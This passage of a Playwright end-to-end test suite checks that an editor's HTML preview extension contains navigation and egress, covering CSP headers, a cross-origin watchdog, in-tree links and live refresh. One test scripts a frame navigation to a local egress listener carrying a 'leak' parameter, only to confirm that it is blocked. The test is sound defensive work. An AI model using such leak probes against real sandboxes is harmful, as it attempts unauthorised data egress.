    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url();

    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('META-REFRESH', { timeout: 10000 });

    // With scripts on the redirect runs, and the host's frame-src 'self' allows the same-origin target (the
    // document's own CSP does not govern its navigation). The frame navigates, and the watchdog, not
    // the CSP, contains it.
    await expect.poll(
        () => page.frames().some(fr => fr.url().includes('/api/preview/')),
        { timeout: 15000 },
    ).toBe(false);
    await expect.poll(
        async () => (await page.request.get(docUrl)).status(),
        { timeout: 10000 },
    ).toBe(404);
    // The person is told what happened, as an app-level modal.
    const modal = page.locator('[data-ext-modal]', { hasText: 'navigate away' });
    await expect(modal).toBeVisible({ timeout: 10000 });
    await modal.locator('[data-ext-modal-footer] button').click();
    await expect(modal).toHaveCount(0);
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
  });

  test('in-tree navigation: links within the project tree are allowed (scripts off)', async ({ page }) => {
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: false, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url(); // .../<token>/<fixture-dir>/ (the doc's own dir)
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    // The first hop: a sibling page, reached by a relative link under the same token.
    await frame.locator('#to-page2').click();
    await expect(frame.locator('#title')).toHaveText('PAGE-2', { timeout: 15000 });
    expect(frame.url()).toContain('/api/preview/');
    expect(frame.url()).toContain(PAGE2_FILE);
    await expect(page.locator('[data-ext-modal]', { hasText: 'navigate away' })).toHaveCount(0);
    await expect(btn).toHaveClass(/active/);
    await expect.poll(async () => (await page.request.get(docUrl)).status(), { timeout: 5000 }).toBe(200);

    await frame.locator('#to-page3').click();
    await expect(frame.locator('#title')).toHaveText('PAGE-3', { timeout: 15000 });
    await expect(page.locator('[data-ext-modal]', { hasText: 'navigate away' })).toHaveCount(0);

    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    await expect(btn).not.toHaveClass(/active/);
  });

  test('scripts-on: in-tree JS navigation is allowed; cross-origin is still contained', async ({ page }) => {
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url();
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    await frame.evaluate(() => { window.location = 'page2.html'; });
    await expect(frame.locator('#title')).toHaveText('PAGE-2', { timeout: 15000 });
    await expect(page.locator('[data-ext-modal]', { hasText: 'navigate away' })).toHaveCount(0);
    await expect(btn).toHaveClass(/active/);
    await expect.poll(async () => (await page.request.get(docUrl)).status(), { timeout: 5000 }).toBe(200);

    // Cross-origin: the host CSP blocks the load before the request, then the watchdog contains it. The
    // navigation record still names page2.
    const egressBeforeNav = egressRequests.length;
    await frame.evaluate((nav) => { window.location = nav; }, `${egressBase}/nav?leak=scripts-on-in-tree-escape`);
    const modal = page.locator('[data-ext-modal]', { hasText: 'navigate away' });
    await expect(modal).toBeVisible({ timeout: 10000 });
    expect(egressRequests, 'blocked navigation must not reach the egress listener').toHaveLength(egressBeforeNav);
    await expect.poll(
        async () => (await page.request.get(docUrl)).status(),
        { timeout: 10000 },
    ).toBe(404);
    // The × is host DOM: `display: flex` is `.close-btn` reaching it from the shared stylesheet.
    const close = modal.locator('.close-btn');
    await expect(close).toBeVisible();
    await expect(close).toHaveCSS('display', 'flex');
    await close.click();
    await expect(modal).toHaveCount(0);
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
  });

  test('navigated sibling documents carry the doc CSP (posture preserved)', async ({ page }) => {
    // A strict posture: scripts on, network off.
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });

    const docResponse = page.waitForResponse(
        (resp) => resp.url().includes('/api/preview/') && resp.request().resourceType() === 'document',
    );
    await btn.click();
    const docUrl = (await docResponse).url();
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    // The document response of the navigated sibling must carry the strict document CSP: a navigated page may
    // not escape the egress posture of the document it came from.
    const page2Response = page.waitForResponse(
        (resp) => resp.url().includes(PAGE2_FILE) && resp.request().resourceType() === 'document',
    );
    await frame.evaluate(() => { window.location = 'page2.html'; });
    const csp = (await page2Response).headers()['content-security-policy'] || '';
    expect(csp, 'navigated sibling doc carries the strict CSP').toContain("connect-src 'none'");
    expect(csp, 'no wildcard in any load-type directive').not.toMatch(
        /(script|style|img|font|media|frame|worker|object)-src[^;]*\*/);
    await expect(frame.locator('#title')).toHaveText('PAGE-2', { timeout: 15000 });
    await expect(page.locator('[data-ext-modal]', { hasText: 'navigate away' })).toHaveCount(0);

    // A sibling that is not a document keeps the no-CSP behaviour. rel.css lives in the document's own
    // directory (docUrl is the fixture directory under the token).
    const cssResp = await page.request.get(docUrl + REL_CSS_FILE);
    expect(cssResp.status()).toBe(200);
    expect(cssResp.headers()['content-security-policy'], 'sibling asset responses carry no doc CSP').toBeUndefined();

    // Flip allow_network and open a page with no probes in it: the fixture's egress probes would really send
    // something, and the afterAll audit must stay green.
    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true, allow_network: true } } });
    await openFile(page, [`html-preview-${TS}`, PAGE2_FILE]);
    await previewButton(page).click();
    const frameN = await previewFrameOf(page);
    await expect(frameN.locator('#title')).toHaveText('PAGE-2', { timeout: 15000 });
    const page3Resp = page.waitForResponse(
        (resp) => resp.url().includes('page3.html') && resp.request().resourceType() === 'document',
    );
    await frameN.evaluate(() => { window.location = 'sub/page3.html'; });
    const cspN = (await page3Resp).headers()['content-security-policy'] || '';
    expect(cspN, 'allow_network → permissive CSP on navigated docs').toContain('connect-src *');
    await expect(frameN.locator('#title')).toHaveText('PAGE-3', { timeout: 15000 });
    await previewButton(page).click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
  });

  test('scripts-on in-tree meta-refresh: same-tree navigation is allowed, no warning', async ({ page }) => {
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: true, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, REFRESH_IN_TREE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });
    await btn.click();
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('META-REFRESH-INTREE', { timeout: 10000 });

    // The 2s refresh navigates to page2.html, which is in the tree, so it is allowed. The check is a decision,
    // because the two failures are different bugs: the title staying META-REFRESH-INTREE means the refresh
    // never happened; the title going null with a warning modal means the extension contained the frame, its
    // /nav lookup having come back stale.
    await expect
        .poll(
            async () => ({
                title: await frame.locator('#title').textContent().catch(() => null),
                warned: await page.locator('[data-ext-modal]', { hasText: 'navigate away' }).count(),
            }),
            { message: 'in-tree meta-refresh must land on PAGE-2 with no containment warning', timeout: 20000 },
        )
        .toEqual({ title: 'PAGE-2', warned: 0 });
    await expect(btn).toHaveClass(/active/);

    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    await expect(btn).not.toHaveClass(/active/);
  });

  test('live refresh is paused while the preview is on another in-tree page', async ({ page }) => {
    await csrfFetch(page, `/api/extensions/${extId}`, { method: 'PUT', body: { config: { allow_scripts: false, allow_network: false } } });

    await openFile(page, [`html-preview-${TS}`, PAGE_FILE]);
    const btn = previewButton(page);
    await expect(btn).toBeVisible({ timeout: 10000 });
    await btn.click();
    const frame = await previewFrameOf(page);
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });

    await frame.locator('#to-page2').click();
    await expect(frame.locator('#title')).toHaveText('PAGE-2', { timeout: 15000 });

    // Edit the code view: the refresh must not move the preview back to the document while the person is
    // browsing.
    const newContent = HTML_FIXTURE.replace('HTML Preview Fixture', `LIVE-BROWSED-${TS}`);
    await page.evaluate((content) => {
      const cm = document.querySelector('.file-editor.active .cm-editor') as any;
      cm.__view.dispatch({ changes: { from: 0, to: cm.__view.state.doc.length, insert: content } });
    }, newContent);
    // Well past the 300ms debounce: still on page2.
    await page.waitForTimeout(1000);
    await expect(frame.locator('#title')).toHaveText('PAGE-2');

    // The self-reference link back to the document serves the stored content; after it, the edit refreshes
    // again.
    await frame.locator('#to-index').click();
    await expect(frame.locator('#title')).toHaveText('HTML Preview Fixture', { timeout: 15000 });
    const backContent = HTML_FIXTURE.replace('HTML Preview Fixture', `LIVE-BACK-${TS}`);
    await page.evaluate((content) => {
      const cm = document.querySelector('.file-editor.active .cm-editor') as any;
      cm.__view.dispatch({ changes: { from: 0, to: cm.__view.state.doc.length, insert: content } });
    }, backContent);
    await expect.poll(() => previewTitle(page), { timeout: 15000 }).toContain(`LIVE-BACK-${TS}`);

    // Toggle off and drop the persisted editor draft so later tests open clean.
    await btn.click();
    await expect(page.locator('.file-editor.active .editor-wrapper')).toBeVisible({ timeout: 10000 });
    const filePath = join(FIXTURE_DIR, PAGE_FILE);
    await deleteStored(page, 'editor-drafts', filePath);
  });

  test('task view: on-disk changes (e.g. agent writes) refresh the preview live', async ({ page }) => {
    test.setTimeout(90000);
    await page.goto('/');
    await page.waitForSelector('.project-item', { timeout: 10000 });
    // The same identity rule as openFile: this spec's fixtures live in the TEST_REPO project, not in
    // "whichever project happens to be first".
    const { id: projectId } = await testRepoProject(page);
    expect(projectId, `project for ${TEST_REPO} exists`).not.toBe('');
    // A task of this spec's own (not the shared global-setup ones), moved back to backlog in the finally.
    const taskId = await createTaskViaApi(page, projectId, `preview live ${TS}`);
    let worktreeDir = '';
    try {
      // Start the task so the executor creates the worktree; wait for the branch.
      await ensureTaskStarted(page, projectId, taskId);
      await expect(async () => {
        const t = await getTaskData(page, projectId, taskId);
        expect(t.branch).toBeTruthy();
      }).toPass({ timeout: 30000 });

      // Write an HTML fixture into the worktree, the way the agent would.
      worktreeDir = await getWorktreeDir(page, projectId, taskId);
      const absDir = join(worktreeDir, `preview-live-${TS}`);
      const absFile = join(absDir, 'index.html');
      mkdirSync(absDir, { recursive: true });
      writeFileSync(absFile, TASK_FIXTURE('V1'));

      // Open the task view; the untracked fixture must appear in the diff column.
      await navigateToTask(page, taskId, projectId);
      const fileSection = page.locator('.diff-file-section', { hasText: `preview-live-${TS}` });
      await expect(fileSection).toBeVisible({ timeout: 30000 });

      // Open the editor from a diff row and start the preview.
      await fileSection.locator('.diff-row-clickable').first().click();
      await expect(page.locator('.file-editor .cm-editor')).toBeVisible({ timeout: 15000 });
      const btn = page.locator('.file-editor .ext-footer-btn', { hasText: 'Preview' });
      await expect(btn).toBeVisible({ timeout: 10000 });
      await btn.click();
      await expect(page.locator('.file-editor .editor-wrapper')).toHaveCSS('display', 'none', { timeout: 10000 });
      const frame = await previewFrameOf(page);
      await expect(frame.locator('#title')).toHaveText('TASK-PREVIEW-V1', { timeout: 15000 });

      // A write from outside (the agent or a terminal) to the file in the worktree.
      writeFileSync(absFile, TASK_FIXTURE('V2'));
      // (a) The diff-mode code view reconciles the on-disk content...
      await expect.poll(() => page.evaluate(() => {
        const cm = document.querySelector('.file-editor .cm-editor') as any;
        return cm ? cm.__view.state.doc.toString() : '';
      }), { timeout: 20000 }).toContain('TASK-PREVIEW-V2');
      // (b) ...and the preview mirrors it.
      await expect.poll(() => previewTitle(page), { timeout: 20000 }).toContain('TASK-PREVIEW-V2');
    } finally {
      try { rmSync(join(worktreeDir, `preview-live-${TS}`), { recursive: true, force: true }); } catch { /* ignore */ }
      // Return the task to backlog: that stops the executor and keeps the shared board helpers stable.
      await csrfFetch(page, `/api/projects/${projectId}/tasks/${taskId}/move`, {
        method: 'POST',
        body: { status: 'backlog' },
      });
    }
  });
});
